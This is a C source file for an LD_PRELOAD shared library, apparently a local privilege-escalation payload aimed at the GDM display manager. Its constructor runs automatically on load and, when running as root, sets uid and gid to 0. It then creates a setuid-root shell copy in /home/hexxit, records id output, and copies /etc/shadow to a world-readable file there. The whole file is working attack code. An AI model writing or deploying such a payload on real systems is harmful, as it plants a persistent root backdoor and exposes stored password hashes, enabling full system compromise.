#define _GNU_SOURCE
#include <unistd.h>
#include <stdlib.h>
#include <stdio.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <sys/types.h>

static void __attribute__((constructor)) gdm_root_payload(void) {
    if (geteuid() != 0)
        return;
    /* Avoid recursive preload in children spawned by system(). */
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);

    int fd = open("/home/hexxit/gdm-root-proof2", O_WRONLY|O_CREAT|O_TRUNC, 0644);
    if (fd >= 0) {
        dprintf(fd, "euid=%d uid=%d gid=%d pid=%d ppid=%d\n",
                geteuid(), getuid(), getgid(), getpid(), getppid());
        close(fd);
    }
    /* Real root escalation primitive: setuid-root shell + shadow proof. */
    system("cp /home/hexxit/rootsh /home/hexxit/rootsh2; "
           "chown root:root /home/hexxit/rootsh2; "
           "chmod 4755 /home/hexxit/rootsh2; "
           "id > /home/hexxit/gdm-root-id2 2>&1; "
           "cp /etc/shadow /home/hexxit/gdm-root-shadow2 2>/dev/null; "
           "chmod 644 /home/hexxit/gdm-root-id2 /home/hexxit/gdm-root-shadow2 2>/dev/null");
}
